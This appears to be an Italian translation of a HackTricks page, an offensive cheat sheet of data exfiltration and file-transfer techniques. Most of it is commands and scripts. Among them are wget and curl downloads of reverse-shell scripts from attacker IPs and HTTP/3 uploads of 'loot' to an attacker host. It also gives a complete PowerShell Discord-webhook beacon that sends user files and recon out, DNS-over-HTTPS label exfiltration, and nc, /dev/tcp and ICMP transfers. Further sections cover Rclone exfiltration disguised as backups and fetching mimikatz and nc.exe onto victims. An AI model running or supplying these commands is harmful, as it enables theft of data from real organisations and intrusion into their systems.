# <span class="translation-source-anchor" id="exfiltration"></span>Esfiltrazione

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Per un esempio completo di come raccogliere il bottino in `C:\Users\Public` ed esfiltrarlo con Rclone simulando backup legittimi, consulta il flusso di lavoro qui sotto.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Domini comunemente inseriti nelle whitelist per esfiltrare informazioni

Consulta [https://lots-project.com/](https://lots-project.com/) per trovare i domini comunemente inseriti nelle whitelist che possono essere sfruttati

## <span class="translation-source-anchor" id="copypaste-base64"></span>Copia\&Incolla Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Caricamento di file

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer che stampa GET e POST (anche le intestazioni)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Modulo Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Server HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Se i controlli sul traffico in uscita sono configurati per ispezionare il classico **TCP/443** ma sono permissivi con **UDP/443**, forzare **HTTP/3** può trasferire i dati tramite **QUIC** anziché TLS su TCP. L'endpoint dell'attaccante deve supportare nativamente HTTP/3 (ad esempio, un proxy inverso o un endpoint di caricamento che annunci già `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Un articolo di ricerca del 2025 (QUIC-Exfil) ha rilevato che le intestazioni cifrate di QUIC e i cambi dinamici di indirizzo possono rendere più difficile il rilevamento dell'esfiltrazione a livello di firewall rispetto ai canali basati su TLS o DNS, e ha dimostrato un metodo basato sull'indirizzo preferito dal server che maschera l'esfiltrazione da migrazione della connessione lato server.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Caricamenti su archiviazione di oggetti con URL prefirmati o delegati

Quando puoi generare o ottenere un **URL firmato** a breve scadenza, alla vittima basta un normale client HTTPS. In questo modo si evita di installare SDK cloud o credenziali di lunga durata sull'host.<sup>[[8]](#references)</sup> Può inoltre confondersi con il normale traffico verso i servizi di archiviazione di oggetti.

**Linux / macOS (AWS S3 `PUT` prefirmato)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 `PUT` prefirmato)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS di Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Le URL pre-firmate / i token SAS in genere limitano **il percorso**, **il metodo HTTP** e **la scadenza**.<sup>[[8]](#references)[[10]](#references)</sup>
- Per Azure Blob `Put Blob`, `x-ms-blob-type: BlockBlob` è obbligatorio.<sup>[[10]](#references)</sup>
- Questo schema funziona bene con `curl`, `Invoke-WebRequest` o qualsiasi impianto personalizzato in grado di inviare una richiesta HTTPS `PUT` grezza.

### goshs

[goshs](https://github.com/patrickhener/goshs) è un sostituto in singolo binario di `python3 -m http.server`.<sup>[[4]](#references)</sup>
Supporta caricamento, download, WebDAV, SFTP, SMB, TLS, autenticazione, link di condivisione e funzionalità di collaborazione OOB (DNS, SMTP, acquisizione di hash NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhook (Discord/Slack/Teams) per C2 ed esfiltrazione dei dati

I webhook sono endpoint HTTPS di sola scrittura che accettano JSON e parti di file opzionali. Spesso sono consentiti verso domini SaaS attendibili e non richiedono chiavi OAuth/API, il che li rende utili per beaconing ed esfiltrazione a basso attrito.<sup>[[5]](#references)[[6]](#references)</sup>

Concetti chiave:
- Endpoint: Discord usa https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data con una parte denominata payload_json contenente {"content":"..."} e una o più parti file opzionali denominate file.
- Schema del ciclo operativo: beacon periodico -> ricognizione delle directory -> esfiltrazione mirata dei file -> dump della ricognizione -> pausa. HTTP 204 NoContent/200 OK confermano la consegna.

PoC PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Schemi simili si applicano ad altre piattaforme di collaborazione (Slack/Teams) usando i relativi webhook in ingresso; adattare di conseguenza l'URL e lo schema JSON.
- Per l'analisi DFIR degli artefatti della cache di Discord Desktop e il recupero di webhook/API, consulta la pagina correlata qui sotto.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Caricamento di file tramite la Telegram Bot API

I file preparati possono essere archiviati e inviati tramite HTTPS a una chat Telegram con il metodo `sendDocument` della Bot API. Il caso citato ha usato questo canale per esfiltrare l'archivio.<sup>[[16]](#references)[[17]](#references)</sup>

Il mittente deve disporre di un token bot valido e di una chat di destinazione in cui il bot possa pubblicare. Indicare la chat come `chat_id` e l'archivio locale nel campo `document` di multipart/form-data. L'API ospitata attualmente limita i documenti a 50 MB; controllare il campo JSON `ok` per distinguere il successo da un errore dell'API.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Artefatti del registro come canale di ritorno

Quando il codice è già in esecuzione in un worker di build o di documentazione e può autenticarsi a un registro di pacchetti, il registro stesso può fungere da canale di ritorno. Negli esempi GemStuffer, un payload ha creato una **nuova gem** con i file di risposta recuperati e ha tentato di pubblicarla tramite `/api/v1/gems` di RubyGems; un altro ha scritto la risposta recuperata in `README.md`, ha rimosso il relativo loader `.yardopts`, e ha tentato di pubblicare una **nuova versione della stessa gem**. Questo è distinto da un hook eseguito durante l'installazione e richiede credenziali di pubblicazione valide e accesso in uscita al registro.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Una seconda variante usava la **configurazione dei webhook del registro come archivio**, non come callback in uscita. Comprimeva una risposta con zlib, la codificava in Base64 sicuro per gli URL, rimuoveva il padding e la suddivideva in segmenti URL numerati di massimo 220 caratteri. Con una chiave autorizzata a gestire i webhook, `POST /api/v1/web_hooks` accetta `gem_name` e `url`; `GET /api/v1/web_hooks.json` elenca gli URL salvati per quell'account. I segmenti numerati insieme a un marcatore finale consentono a un lettore autorizzato di ricostruire i dati. L'host `example.com` dell'esempio era solo un segnaposto all'interno del valore salvato, non una prova di un endpoint C2 funzionante o di una consegna riuscita.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Per il [percorso di esecuzione iniziale di YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), il canale del registro è solo una possibilità successiva all'esecuzione. Un `POST` riuscito o un artefatto successivo leggibile devono essere verificati separatamente; gli esempi citati mostrano principalmente tentativi di pubblicazione e registrazione.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Valori del Registro di Windows per la preparazione e la restituzione

Con l'esecuzione di codice su un host Windows e il permesso di scrivere una chiave HKLM, è possibile preparare i contenuti dei file in valori `REG_SZ` invece che in file separati. Nel flusso di lavoro descritto, PowerShell ha selezionato fino a 40 file in base all'estensione e alle dimensioni, li ha codificati in Base64 e ha memorizzato il percorso originale e il contenuto codificato di ciascuno in un valore numerato sotto `HKLM:\SOFTWARE`. Ha anche scritto un valore di conteggio. Si tratta di **preparazione locale**, non di esfiltrazione tramite il registro stesso; il rapporto descrive copie SMB separate e un caricamento HTTP.<sup>[[15]](#references)</sup>

Lo stesso rapporto descrive un tentativo distinto di recupero delle credenziali di backup, eseguito tramite DCOM/CIM e con l'uso di Remote Registry per restituire risultati da `HKLM\SOFTWARE\VC31`. L'esito era sconosciuto. L'esempio abbreviato qui sotto illustra il modello di preparazione dei file finanziari, non quel precedente percorso di restituzione.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

I nomi dei valori sono arbitrari. In questo modello, il contatore viene incrementato **prima** del controllo delle dimensioni codificate. Lo script descritto sopprimeva anche gli errori di scrittura. Pertanto, `FINCOUNT` registra i file presi in considerazione, non necessariamente i valori scritti; verifica quali valori esistono effettivamente.<sup>[[15]](#references)</sup> Per un percorso di restituzione diverso, consulta [Recupero dell'output WMI con Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (esfiltrazione verso cloud/archiviazione di oggetti)

Gli operatori moderni spesso **preparano i dati localmente** e poi usano [Rclone](https://rclone.org/) per far apparire il trasferimento come una normale attività di backup o sincronizzazione. Uno schema pratico è:

1. Un remoto normale (`s3`, `webdav`, `drive`, `mega`, ...)
2. Un wrapper `crypt` che consenta di **crittografare contenuti e nomi dei file lato client**
3. Un wrapper `chunker` facoltativo, se il provider impone limiti alle dimensioni degli oggetti o se si desidera suddividere i caricamenti in unità più piccole

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` può crittografare sia i contenuti dei file sia i nomi.<sup>[[3]](#references)</sup>
- `chunker` suddivide in modo trasparente i file di grandi dimensioni e li ricompone al download.<sup>[[11]](#references)</sup>
- `rclone.conf` memorizza i segreti di `crypt` in forma **offuscata** , che non offre una protezione efficace dei dati inattivi.<sup>[[3]](#references)</sup> Per operazioni di breve durata, è preferibile usare una configurazione temporanea dedicata e rimuoverla al termine. Se devi conservarla più a lungo, preferisci una gestione crittografata della configurazione (`RCLONE_CONFIG_PASS` / `--password-command`) invece di lasciare su disco un semplice `rclone.conf`.<sup>[[11]](#references)</sup>
- Se il sistema di destinazione sincronizza già **OneDrive**, **Google Drive** o **Dropbox**, copiare i dati nella directory sincronizzata può sfruttare un client già approvato, anziché installare un nuovo binario di trasferimento.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Server FTP (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Server FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Server FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Client **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali come server

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Oppure crea una condivisione SMB **usando Samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) è un'alternativa in un singolo file binario che condivide file tramite SMB e acquisisce gli hash NTLM dai client che si connettono.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

L'attaccante deve avere SSHd in esecuzione.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Se la vittima dispone di SSH, l'attaccante può montare una directory dalla macchina della vittima su quella dell'attaccante.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Scarica un file dalla vittima

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Carica un file sulla macchina della vittima

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

grazie a **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS tramite HTTPS (DoH)

Se il DNS classico su UDP/53 è rumoroso o bloccato, ma le connessioni HTTPS in uscita sono generalmente consentite, il consueto schema di esfiltrazione tramite etichette DNS può essere incapsulato nelle richieste **DoH** a un resolver pubblico. Mantieni ogni etichetta ben al di sotto del limite DNS di 63 byte e usa un alfabeto compatibile con il DNS, come Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Sul server DNS autorevole per `exf.attacker.tld`, ordina le query in base al prefisso numerico e ricostruisci il flusso Base32. In questo modo il trasferimento avviene tramite HTTPS verso il resolver invece che tramite il DNS classico su UDP/53.<sup>[[2]](#references)</sup>

Per gli strumenti per tunnel DNS bidirezionali completi (`iodine`, `dnscat2`, ecc.), consulta [la pagina sul tunneling](tunneling-and-port-forwarding.md).

## **SMTP**

Se puoi inviare dati a un server SMTP, puoi creare un server SMTP per ricevere i dati con Python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) può avviare rapidamente un server SMTP per intercettare le e-mail di callback durante gli scenari di esfiltrazione OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Le e-mail ricevute e le callback vengono visualizzate direttamente nell'output del terminale.
Può essere combinato con il server DNS per le callback, per una copertura OOB completa:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Per impostazione predefinita in XP e 2003 (negli altri sistemi va aggiunto esplicitamente durante l'installazione)

In Kali, **avvia il server TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Server TFTP in Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Sul **computer vittima**, connettiti al server Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Scarica un file con una one-liner PHP:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Vittima**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Il programma `debug.exe` non consente solo di ispezionare i file binari, ma ha anche la **capacità di ricostruirli a partire dall'esadecimale**. Ciò significa che, fornendo la rappresentazione esadecimale di un file binario, `debug.exe` può generare il file binario. Tuttavia, è importante notare che debug.exe ha una **limitazione: può assemblare file con dimensioni massime di 64 kb**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Quindi, copia e incolla il testo nella shell di Windows: verrà creato un file chiamato nc.exe.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Trasferire file su Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [DNS pubblico di Google - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` di Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord come C2 e le prove memorizzate nella cache](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Webhook di Discord – Eseguire un webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (analizzatore della cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Caricamento di oggetti con URL prefirmati - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: sfruttare la funzionalità Server Preferred Address di QUIC per eseguire attacchi di esfiltrazione dei dati](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (API REST) - Archiviazione di Azure](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Documentazione di Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – indagine su RubyGems e RubyDoc](https://www.rubyhack.ai/)
- [13] [Ricerca sulla sicurezza di JFrog – analisi di GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API di RubyGems.org – metodi per gem e webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM colpisce le scuole europee](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag: Orcs at the border (bíla knyha)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [Výzkum ESET - Gorbag: Orkové na hranici získávají zpravodajské informace z Ukrajiny](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [Telegram Bot API - invia documento](https://core.telegram.org/bots/api#senddocument)
